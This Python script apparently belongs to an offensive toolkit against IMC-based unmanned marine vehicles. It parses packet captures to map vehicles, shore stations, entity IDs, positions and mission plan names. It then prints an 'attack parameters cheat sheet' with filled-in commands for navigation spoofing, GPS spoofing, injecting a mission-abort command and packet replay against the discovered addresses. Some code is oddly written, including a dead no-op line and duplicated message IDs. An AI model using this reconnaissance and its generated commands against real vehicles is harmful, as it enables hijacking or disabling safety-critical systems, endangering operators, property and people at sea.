#!/usr/bin/env python3

import argparse
import struct
import sys
import time
from collections import defaultdict

import imc

MSG_NAMES = {
    0: "EntityState", 1: "QueryEntityState", 2: "EntityInfo",
    5: "EntityList", 6: "CpuUsage", 7: "TransportBindings",
    8: "RestartSystem", 9: "DevCalibrationControl",
    10: "DevCalibrationState", 11: "EntityActivationState",
    14: "EntityParameters", 15: "QueryEntityParameters",
    16: "VehicleOperationalLimits",
    50: "SimulatedState",
    100: "Heartbeat", 101: "Announce", 102: "AnnounceService",
    150: "Heartbeat", 151: "Announce",
    170: "RemoteActionsRequest", 171: "RemoteActions",
    200: "GpsFix", 253: "GpsFix", 254: "EulerAngles",
    256: "AngularVelocity", 257: "Acceleration",
    258: "MagneticField", 259: "GroundVelocity",
    260: "WaterVelocity", 261: "Velocity", 263: "Temperature",
    264: "Pressure", 265: "Depth", 266: "DepthOffset",
    270: "Salinity", 271: "SoundSpeed",
    280: "Conductivity",
    290: "Distance", 292: "Voltage", 293: "Current",
    295: "Rpm", 297: "Throttle",
    300: "ServoPosition", 301: "DeviceState",
    304: "RemoteActionsRequest",
    350: "EstimatedState", 351: "EstimatedStreamVelocity",
    354: "NavigationUncertainty", 355: "NavigationData",
    360: "DesiredHeading", 361: "DesiredZ",
    362: "DesiredSpeed", 363: "DesiredRoll",
    364: "DesiredPitch",
    400: "DesiredPath", 401: "DesiredControl",
    402: "DesiredHeadingRate",
    406: "PathControlState", 407: "AllocatedControlTorques",
    408: "ControlParcel",
    450: "Goto", 451: "PopUp", 452: "Teleoperation",
    454: "IdleManeuver", 457: "Loiter", 460: "TeleoperationDone",
    462: "Elevator", 464: "FollowReference",
    468: "Reference", 469: "FollowRefState",
    480: "VehicleFormation",
    491: "ManeuverControlState",
    500: "FuelLevel", 501: "GpsNavData",
    502: "ServoPosition", 503: "DeviceState",
    506: "EmergencyControl", 507: "EmergencyControlState",
    510: "EntityMonitoringState",
    551: "PlanSpecification", 553: "PlanManeuver",
    556: "PlanDB", 558: "PlanControlState",
    559: "PlanControl",
    561: "SoiCommand", 564: "SoiState",
    800: "LoggingControl", 801: "LogBookEntry",
    802: "LogBookControl",
    900: "VehicleCommand", 901: "VehicleState",
    1014: "PowerChannelState",
}


def read_imc_packets(filepath):
    packets = []
    with open(filepath, "rb") as f:
        ghdr = f.read(24)
        if len(ghdr) < 24:
            sys.exit("Not a valid pcap file")

        magic = struct.unpack("<I", ghdr[:4])[0]
        if magic == 0xA1B2C3D4:
            endian = "<"
        elif magic == 0xD4C3B2A1:
            endian = ">"
        else:
            sys.exit(f"Unknown pcap magic: 0x{magic:08X}")

        link_type = struct.unpack(endian + "HHiIII", ghdr[4:])[5]
        if link_type != 1:
            sys.exit(f"Unsupported link type: {link_type}")

        while True:
            rec_hdr = f.read(16)
            if len(rec_hdr) < 16:
                break
            ts_sec, ts_usec, incl_len, _ = struct.unpack(endian + "IIII", rec_hdr)
            raw = f.read(incl_len)
            if len(raw) < incl_len:
                break

            if len(raw) < 14:
                continue
            eth_type = struct.unpack(">H", raw[12:14])[0]
            if eth_type != 0x0800:
                continue

            ip_ihl = (raw[14] & 0x0F) * 4
            if raw[14 + 9] != 17:
                continue

            ip_src = raw[26:30]
            ip_dst = raw[30:34]

            udp_off = 14 + ip_ihl
            if len(raw) < udp_off + 8:
                continue
            src_port, dst_port = struct.unpack(">HH", raw[udp_off:udp_off + 4])
            payload = raw[udp_off + 8:]

            if len(payload) < 22:
                continue
            sync = struct.unpack("<H", payload[:2])[0]
            if sync != 0xFE54:
                continue

            hdr = imc.parse_header(payload)
            if not hdr:
                continue

            ts = ts_sec + ts_usec / 1e6
            ip_src_str = ".".join(str(b) for b in ip_src)
            ip_dst_str = ".".join(str(b) for b in ip_dst)

            packets.append({
                "ts": ts,
                "ip_src": ip_src_str,
                "ip_dst": ip_dst_str,
                "src_port": src_port,
                "dst_port": dst_port,
                "mgid": hdr["mgid"],
                "src": hdr["src"],
                "src_ent": hdr["src_ent"],
                "dst": hdr["dst"],
                "dst_ent": hdr["dst_ent"],
                "size": hdr["size"],
                "payload": payload[20:-2],
                "raw": payload,
            })

    return packets


def extract_announces(packets):
    systems = {}
    for p in packets:
        if p["mgid"] != 151:
            continue
        payload = p["payload"]
        if len(payload) < 2:
            continue
        name_len = struct.unpack("<H", payload[:2])[0]
        if len(payload) < 2 + name_len:
            continue
        name = payload[2:2 + name_len].decode("utf-8", errors="replace")
        off = 2 + name_len
        if len(payload) < off + 29:
            continue
        sys_type, owner = struct.unpack("<BH", payload[off:off + 3])
        lat, lon, height = struct.unpack("<ddf", payload[off + 3:off + 23])
        svc_len = struct.unpack("<H", payload[off + 23:off + 25])[0]
        services = ""
        if len(payload) >= off + 25 + svc_len:
            services = payload[off + 25:off + 25 + svc_len].decode("utf-8", errors="replace")

        import math
        systems[p["src"]] = {
            "name": name,
            "sys_type": sys_type,
            "lat": math.degrees(lat),
            "lon": math.degrees(lon),
            "ip": p["ip_src"],
            "services": services,
        }
    return systems


def extract_entity_map(packets):
    entities = defaultdict(lambda: defaultdict(set))
    for p in packets:
        entities[p["src"]][p["mgid"]].add(p["src_ent"])
    return entities


def extract_plan_names(packets):
    plans = set()
    for p in packets:
        if p["mgid"] not in (556, 559):
            continue
        payload = p["payload"]
        if p["mgid"] == 559 and len(payload) >= 6:
            off = 4
            plan_len = struct.unpack("<H", payload[off:off + 2])[0]
            if len(payload) >= off + 2 + plan_len and plan_len > 0:
                plans.add(payload[off + 2:off + 2 + plan_len].decode("utf-8", errors="replace"))
    return plans


def msg_name(mgid):
    return MSG_NAMES.get(mgid, f"msg_{mgid}")


def format_addr(addr):
    return f"0x{addr:04X}"


def print_summary(packets, outfile=None):
    out = outfile or sys.stdout

    if not packets:
        out.write("No IMC packets found.\n")
        return

    duration = packets[-1]["ts"] - packets[0]["ts"]
    rate = len(packets) / duration if duration > 0 else 0

    out.write(f"{'=' * 60}\n")
    out.write(f"IMC Traffic Summary\n")
    out.write(f"{'=' * 60}\n\n")
    out.write(f"Packets:    {len(packets)}\n")
    out.write(f"Duration:   {duration:.1f}s\n")
    out.write(f"Rate:       {rate:.1f} pkt/s\n\n")

    systems = extract_announces(packets)
    src_addrs = set(p["src"] for p in packets)

    out.write(f"{'=' * 60}\n")
    out.write(f"Systems discovered\n")
    out.write(f"{'=' * 60}\n\n")

    for addr in sorted(src_addrs):
        info = systems.get(addr)
        if info:
            out.write(f"  {format_addr(addr)}  {info['name']:<30s}  {info['ip']}\n")
            type_names = {0: "CCU", 1: "Vehicle", 2: "UUV", 6: "USV"}
            out.write(f"           type={type_names.get(info['sys_type'], str(info['sys_type']))}  "
                       f"pos=({info['lat']:.4f}, {info['lon']:.4f})\n")
            if info["services"]:
                for svc in info["services"].split(";"):
                    svc = svc.strip()
                    if svc:
                        out.write(f"           {svc}\n")
        else:
            ips = set(p["ip_src"] for p in packets if p["src"] == addr)
            out.write(f"  {format_addr(addr)}  (no Announce)  {', '.join(sorted(ips))}\n")
        out.write("\n")

    out.write(f"{'=' * 60}\n")
    out.write(f"Message types ({len(set(p['mgid'] for p in packets))} unique)\n")
    out.write(f"{'=' * 60}\n\n")

    msg_counts = defaultdict(int)
    msg_sources = defaultdict(set)
    for p in packets:
        msg_counts[p["mgid"]] += 1
        msg_sources[p["mgid"]].add(p["src"])

    out.write(f"  {'mgid':>5s}  {'count':>7s}  {'rate':>7s}  {'name':<30s}  sources\n")
    out.write(f"  {'-----':>5s}  {'-------':>7s}  {'-------':>7s}  {'----':<30s}  -------\n")

    for mgid, count in sorted(msg_counts.items(), key=lambda x: -x[1]):
        r = count / duration if duration > 0 else 0
        srcs = ", ".join(format_addr(a) for a in sorted(msg_sources[mgid]))
        out.write(f"  {mgid:5d}  {count:7d}  {r:6.1f}/s  {msg_name(mgid):<30s}  {srcs}\n")

    out.write(f"\n{'=' * 60}\n")
    out.write(f"Traffic direction\n")
    out.write(f"{'=' * 60}\n\n")

    pair_counts = defaultdict(int)
    for p in packets:
        pair_counts[(p["src"], p["dst"])].append(p) if False else None
        pair_counts[(format_addr(p["src"]), format_addr(p["dst"]))] += 1

    for (src, dst), count in sorted(pair_counts.items(), key=lambda x: -x[1])[:15]:
        pct = count / len(packets) * 100
        out.write(f"  {src} -> {dst}  {count:7d}  ({pct:.1f}%)\n")

    out.write(f"\n{'=' * 60}\n")
    out.write(f"Entity IDs per system (for --src-ent spoofing)\n")
    out.write(f"{'=' * 60}\n\n")

    entity_map = extract_entity_map(packets)
    key_messages = [253, 350, 355, 150, 559, 50]

    for addr in sorted(entity_map.keys()):
        name = systems.get(addr, {}).get("name", "")
        out.write(f"  {format_addr(addr)} ({name}):\n")
        for mgid in key_messages:
            if mgid in entity_map[addr]:
                ents = sorted(entity_map[addr][mgid])
                out.write(f"    {msg_name(mgid):<25s} (mgid {mgid:3d}):  "
                           f"entity {', '.join(str(e) for e in ents)}\n")
        out.write("\n")

    plans = extract_plan_names(packets)
    if plans:
        out.write(f"{'=' * 60}\n")
        out.write(f"Plan names observed\n")
        out.write(f"{'=' * 60}\n\n")
        for p in sorted(plans):
            out.write(f"  {p}\n")
        out.write("\n")

    out.write(f"{'=' * 60}\n")
    out.write(f"Network endpoints\n")
    out.write(f"{'=' * 60}\n\n")

    ip_port_pairs = defaultdict(int)
    for p in packets:
        ip_port_pairs[(p["ip_src"], p["src_port"], p["ip_dst"], p["dst_port"])] += 1

    out.write(f"  {'source':>21s}  {'destination':>21s}  {'packets':>7s}\n")
    out.write(f"  {'------':>21s}  {'-----------':>21s}  {'-------':>7s}\n")
    for (ip_s, sp, ip_d, dp), count in sorted(ip_port_pairs.items(), key=lambda x: -x[1])[:10]:
        out.write(f"  {ip_s}:{sp:<5d}  {ip_d}:{dp:<5d}  {count:7d}\n")

    out.write(f"\n{'=' * 60}\n")
    out.write(f"Attack parameters cheat sheet\n")
    out.write(f"{'=' * 60}\n\n")

    vehicle_addrs = [a for a in sorted(src_addrs) if a < 0x4000]
    ccu_addrs = [a for a in sorted(src_addrs) if a >= 0x4000]

    dst_ports = defaultdict(lambda: defaultdict(int))
    for p in packets:
        dst_ports[p["ip_dst"]][p["dst_port"]] += 1

    def top_port(ip):
        if ip in dst_ports:
            return max(dst_ports[ip], key=dst_ports[ip].get)
        return 6002

    if vehicle_addrs:
        v = vehicle_addrs[0]
        v_name = systems.get(v, {}).get("name", "vehicle")
        v_ip = systems.get(v, {}).get("ip", "?")
        v_port = top_port(v_ip)
        v_es_ent = sorted(entity_map.get(v, {}).get(350, {0xFF}))
        v_gf_ent = sorted(entity_map.get(v, {}).get(253, {0xFF}))

        out.write(f"  Vehicle:         {format_addr(v)} ({v_name})\n")
        out.write(f"  Vehicle IP:      {v_ip}:{v_port}\n")

        c_ip = "?"
        c_port = 6001
        if ccu_addrs:
            c = ccu_addrs[0]
            c_name = systems.get(c, {}).get("name", "ccu")
            c_ip = systems.get(c, {}).get("ip", "?")
            c_port = top_port(c_ip)
            out.write(f"  Shore (CCU):     {format_addr(c)} ({c_name})\n")
            out.write(f"  Shore IP:        {c_ip}:{c_port}\n")

        out.write(f"\n  Nav spoofing (fool shore):\n")
        out.write(f"    inject.py --target {c_ip}:{c_port} "
                   f"--src {format_addr(v)} --src-ent {v_es_ent[0]} estate ...\n")

        out.write(f"\n  GPS spoofing (fool vehicle):\n")
        out.write(f"    inject.py --target {v_ip}:{v_port} "
                   f"--src {format_addr(v)} --src-ent {v_gf_ent[0]} gpsfix ...\n")

        out.write(f"\n  Command injection (abort mission):\n")
        if ccu_addrs:
            out.write(f"    inject.py --target {v_ip}:{v_port} "
                       f"--src {format_addr(ccu_addrs[0])} plancontrol --op stop\n")

        out.write(f"\n  Replay:\n")
        out.write(f"    replay.py CAPTURE.pcap --target {v_ip}:{v_port} --mgid 350\n")

    out.write("\n")


def main():
    parser = argparse.ArgumentParser(description="Extract IMC traffic summary from a pcap file")
    parser.add_argument("pcap", help="Path to pcap file")
    parser.add_argument("-o", "--output", help="Write summary to file")

    args = parser.parse_args()

    packets = read_imc_packets(args.pcap)

    if args.output:
        with open(args.output, "w") as f:
            print_summary(packets, f)
        print(f"Summary written to {args.output}")
    else:
        print_summary(packets)


if __name__ == "__main__":
    main()
